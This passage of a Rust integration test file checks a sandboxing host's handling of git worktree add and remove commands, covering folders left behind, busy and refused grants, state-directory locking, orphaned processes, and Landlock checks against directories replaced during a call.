    assert_eq!((&d["code"], &d["grant"]["entry"]), (&json!(0), &Value::Null), "{d}");
    assert_eq!(d["grant"]["folder"], json!({ "root": r, "name": "sub/wt" }), "{d}");
    assert_eq!(std::fs::read_to_string(r.join("sub/wt/a.txt")).unwrap(), "a\n");
    assert_eq!(d["ok"], false, "{d}");
    let why = format!(
        "git ended with exit 0 and left the worktree's folder {}: it was not removed, and git no longer lists it as a \
         worktree",
        r.join("sub/wt").display()
    );
    assert_eq!(d["error"], json!({ "code": "FolderLeft", "message": why }));
    // One that git refuses leaves its folder too, and has git's own exit code and no error of the host.
    let mut h2 = Host::start();
    h2.ok("configure", json!({ "roots": [r] }));
    std::fs::write(r.join("sub/w2/new.txt"), "n\n").unwrap();
    let d = worktree(&mut h2, &r, &["remove", "sub/w2"]).unwrap();
    assert_eq!((&d["code"], &d["ok"], d.get("error")), (&json!(128), &json!(false), None), "{d}");
    std::fs::remove_file(r.join("sub/w2/new.txt")).unwrap();
    // One that removes its folder is ok, and has no error.
    let d = worktree(&mut h2, &r, &["remove", "sub/w2"]).unwrap();
    assert_eq!((&d["ok"], d.get("error")), (&json!(true), None), "{d}");
    assert!(!r.join("sub/w2").exists());
    [h, h2].into_iter().for_each(|h| h.close());
}

#[test]
fn a_remove_that_leaves_its_folder_and_its_entry_says_nothing_of_the_list() {
    let (_d, r) = root();
    committed(&r, &[("a.txt", "a\n")]);
    worktrees_of(&r, &["wt"]);
    let bin = git_whose_remove_runs("exit 0");
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r], "path": [bin.path().canonicalize().unwrap(), "/usr/bin", "/bin"] }));
    if !offers_grant(&mut h) {
        return h.close();
    }
    let d = worktree(&mut h, &r, &["remove", "wt"]).unwrap();
    let named = |n: &str| json!({ "root": r, "name": n });
    assert_eq!((&d["code"], &d["ok"]), (&json!(0), &json!(false)), "{d}");
    let grant =
        json!({ "kind": "git-worktree", "entry": named(".git/worktrees/wt"), "folder": named("wt"), "unexpected": [] });
    assert_eq!(d["grant"], grant);
    let folder = r.join("wt");
    let why = format!("git ended with exit 0 and left the worktree's folder {}: it was not removed", folder.display());
    assert_eq!(d["error"], json!({ "code": "FolderLeft", "message": why }));
    h.close();
}

#[test]
fn the_root_a_busy_answer_names_is_escaped_and_bounded() {
    let (_d, above) = root();
    let r = above.join(format!("a\nb{}", "x".repeat(200))).join("y".repeat(200));
    std::fs::create_dir_all(&r).unwrap();
    committed(&r, &[("a.txt", "a\n")]);
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    if !cfg!(target_os = "macos") || !offers_grant(&mut h) {
        return h.close();
    }
    worktrees_of(&r, &["wt"]);
    // A registered group, since macOS starts no sandboxed call in a root with so long a path.
    let g = own_group("sleep 30 & wait");
    h.ok("register", json!({ "pgid": g.id(), "owner": { "session": "s" } }));
    let shown: String = r.to_str().unwrap().replace('\n', "?").chars().take(256).collect();
    let why = format!(
        "another command is still running that may write in {shown}…: run this command again when that one has ended"
    );
    assert_eq!(worktree(&mut h, &r, &["remove", "wt"]), Err(("Busy".into(), why)));
    kill_group(g);
    h.close();
}

#[test]
fn a_remove_with_the_grant_is_refused_only_where_the_hosts_state_directory_cannot_be_locked() {
    use std::os::unix::fs::PermissionsExt;
    let (_d, r) = root();
    committed(&r, &[("a.txt", "a\n")]);
    let state = tempfile::tempdir().unwrap();
    let dir = state.path().join("owners");
    std::fs::create_dir_all(dir.join("starts.lock")).unwrap();
    std::fs::set_permissions(&dir, std::fs::Permissions::from_mode(0o700)).unwrap();
    let mut h = Host::start_in(&dir, &[]);
    h.ok("configure", json!({ "roots": [r] }));
    if !offers_grant(&mut h) {
        return h.close();
    }
    assert_eq!(worktree(&mut h, &r, &["add", "wt"]).unwrap()["code"], 0, "an add does not run alone");
    let why =
        "this host cannot lock its state directory, so it cannot keep other calls out while it removes a worktree";
    assert_eq!(worktree(&mut h, &r, &["remove", "wt"]), Err(("GrantRefused".into(), why.into())));
    assert!(r.join("wt/a.txt").exists());
    // The control: the same steps once the lock can be taken.
    std::fs::remove_dir(dir.join("starts.lock")).unwrap();
    let d = worktree(&mut h, &r, &["remove", "wt"]).unwrap();
    assert_eq!(d["code"], 0, "{d}");
    assert!(!r.join("wt").exists() && !r.join(".git/worktrees/wt").exists());
    h.close();
}

#[test]
fn a_folder_with_a_store_in_progress_is_not_removed_and_the_store_ends() {
    // In the build's own temp directory: `mount` refuses a folder under /tmp on Linux, where `root` makes one.
    let d = tempfile::tempdir_in(env!("CARGO_TARGET_TMPDIR")).unwrap();
    let r = d.path().canonicalize().unwrap();
    committed(&r, &[("a.txt", "a\n")]);
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    if !offers_grant(&mut h) {
        return h.close();
    }
    assert_eq!(worktree(&mut h, &r, &["add", "wt", "HEAD"]).unwrap()["code"], 0);
    let m = h.ok("mount", json!({ "session": "s1", "path": r, "mode": "rw" }))["id"].clone();
    let store = json!({ "session": "s1", "mount": m, "path": "wt/new.txt", "size": 3, "basis": null });
    let id = h.ok("store", store)["id"].clone();
    let bytes = base64::engine::general_purpose::STANDARD.encode("new");
    h.ok("write", json!({ "id": id, "offset": 0, "bytes": { "$bytes": bytes } }));
    // pin: the store's temporary file is an untracked file to git, which removes no folder that has one.
    let d = worktree(&mut h, &r, &["remove", "wt"]).unwrap();
    assert_eq!(d["code"], 128, "{d}");
    assert_eq!(d["grant"]["folder"]["name"], "wt", "{d}");
    assert_eq!(d["grant"]["entry"]["name"], ".git/worktrees/wt", "{d}");
    assert_eq!(std::fs::read_to_string(r.join("wt/a.txt")).unwrap(), "a\n");
    h.ok("commit", json!({ "id": id }));
    assert_eq!(std::fs::read_to_string(r.join("wt/new.txt")).unwrap(), "new");
    // With no store in progress and no other new file, the same command removes it.
    std::fs::remove_file(r.join("wt/new.txt")).unwrap();
    let d = worktree(&mut h, &r, &["remove", "wt"]).unwrap();
    assert_eq!(d["code"], 0, "{d}");
    assert!(!r.join("wt").exists() && !r.join(".git/worktrees/wt").exists());
    h.close();
}

#[test]
fn an_add_whose_folder_was_replaced_says_so_and_leaves_no_entry_for_the_other_one() {
    let (_d, r, mut h) = grant_repo(&[("a.txt", "a\n")]);
    many_files(&r);
    if !offers_grant(&mut h) {
        return h.close();
    }
    let (id, pid) = stopped_grant(&mut h, &r, &["add", "wt"]);
    std::fs::rename(r.join("wt"), r.join("aside")).unwrap();
    std::fs::create_dir(r.join("wt")).unwrap();
    std::fs::write(r.join("wt/mine"), "x").unwrap();
    signal_group(&pid, rustix::process::Signal::CONT);
    let d = h.done(&id);
    let want = json!({ "kind": "git-worktree", "entry": null, "folder": null, "unexpected": [], "replaced": true });
    assert_eq!(d["grant"], want, "{d}");
    assert_eq!(d["timedOut"], false, "git ended by itself: {d}");
    assert_eq!(std::fs::read_dir(r.join(".git/worktrees")).unwrap().count(), 0);
    assert_eq!(std::fs::read_to_string(r.join("wt/mine")).unwrap(), "x", "what is there is left");
    h.close();
}

#[test]
#[cfg(target_os = "linux")]
fn exec_under_starts_nothing_when_one_directory_it_compares_is_another_or_may_be_written() {
    let abi = Command::new(env!("CARGO_BIN_EXE_wmlhost")).arg("landlock-abi").output().unwrap();
    let Ok(abi) = text(&abi.stdout).trim().parse::<i32>() else { return };
    if abi < 1 {
        return;
    }
    use std::os::unix::fs::MetadataExt;
    let (_d, r) = root();
    let same = |p: &Path| {
        let m = std::fs::metadata(p).unwrap();
        json!({ "path": p, "dev": m.dev(), "ino": m.ino() })
    };
    let dirs: Vec<PathBuf> = (0..3).map(|i| r.join(format!("d{i}"))).collect();
    dirs.iter().for_each(|d| std::fs::create_dir(d).unwrap());
    let run = |rules: &Value, more: &[String]| {
        let mut c = Command::new(env!("CARGO_BIN_EXE_wmlhost"));
        let out = c.arg("exec-under").arg(rules.to_string()).args(more).args(["--", "echo", "RAN"]).output().unwrap();
        (out.status.code(), text(&out.stdout), text(&out.stderr))
    };
    let mut rules =
        json!({ "abi": abi, "exec": [], "writeEdit": [], "writeFiles": [], "writeTrees": [], "writeNodes": [] });
    rules["same"] = dirs.iter().map(|d| same(d)).collect();
    // The control: each is the one it was.
    assert_eq!(run(&rules, &[]), (Some(0), "RAN\n".into(), String::new()));
    let refused = "wmlhost exec-under: a directory the command works in was replaced while the call was starting\n";
    // guards: a compare of the first directory alone, or of none.
    for d in &dirs {
        let aside = r.join("aside");
        std::fs::rename(d, &aside).unwrap();
        std::fs::create_dir(d).unwrap();
        assert_eq!(run(&rules, &[]), (Some(2), String::new(), refused.into()), "{d:?}");
        std::fs::remove_dir(d).unwrap();
        std::os::unix::fs::symlink("aside", d).unwrap();
        assert_eq!(run(&rules, &[]), (Some(2), String::new(), refused.into()), "{d:?}, a link to it");
        std::fs::remove_file(d).unwrap();
        std::fs::rename(&aside, d).unwrap();
    }
    // One that is to be read-only here, and is not.
    let more = [json!([same(Path::new("/proc"))]).to_string(), json!([same(&dirs[0])]).to_string()];
    assert_eq!(run(&rules, &more[1..]), (Some(2), String::new(), refused.into()));
    assert_eq!(run(&rules, &more), (Some(2), String::new(), refused.into()));
}

#[test]
fn a_running_orphan_makes_a_grant_busy_on_linux_as_soon_as_its_host_is_gone() {
    // Ten times: the grant is asked for while the orphan's row changes hands.
    for round in 0..10 {
        let (_d, r) = root();
        committed(&r, &[("a.txt", "a\n")]);
        let state = tempfile::tempdir().unwrap();
        let dir = state.path().join("owners");
        let (mut owner, mut h) = (Host::start_in(&dir, &[]), Host::start_in(&dir, &[]));
        owner.ok("configure", json!({ "roots": [r] }));
        h.ok("configure", json!({ "roots": [r] }));
        if !offers_grant(&mut h) {
            owner.close();
            return h.close();
        }
        // It runs before its host goes: `marker_call` waits for the file it makes.
        marker_call(&mut owner, &r, 3, json!({ "onOwnerLoss": "orphan", "orphanTimeoutMs": 60_000 }));
        owner.close();
        let got = worktree(&mut h, &r, &["add", "wt"]);
        let orphans = h.ok("status", json!({}))["orphans"].clone();
        assert_eq!(orphans.as_array().map(Vec::len), Some(1), "round {round}: it still runs: {orphans}");
        match cfg!(target_os = "linux") {
            true => assert_eq!(got.map_err(|e| e.0), Err("Busy".into()), "round {round}: {orphans}"),
            false => assert_eq!(got.unwrap()["code"], 0),
        }
        h.close();
    }
}

#[test]
fn a_worktree_is_removed_from_among_a_thousand_directories() {
    let (_d, r, mut h) = grant_repo(&[("a.txt", "a\n")]);
    if !offers_grant(&mut h) {
        return h.close();
    }
    assert_eq!(worktree(&mut h, &r, &["add", "wt"]).unwrap()["code"], 0);
    // With `.git`, as many as Linux holds one by one for the call.
    for i in 1..window_ml_host::grant::MAX_BESIDE {
        std::fs::create_dir(r.join(format!("d{i}"))).unwrap();
    }
    let began = std::time::Instant::now();
    let d = worktree(&mut h, &r, &["remove", "wt"]).unwrap();
    let took = began.elapsed();
    assert_eq!(d["code"], 0, "{d}: {}", text(&h.read_all(&d["stderr"])));
    assert!(took < Duration::from_secs(20), "it took {took:?}");
    assert_eq!(std::fs::read_dir(&r).unwrap().count(), window_ml_host::grant::MAX_BESIDE + 1, "nothing else went");
    h.close();
}
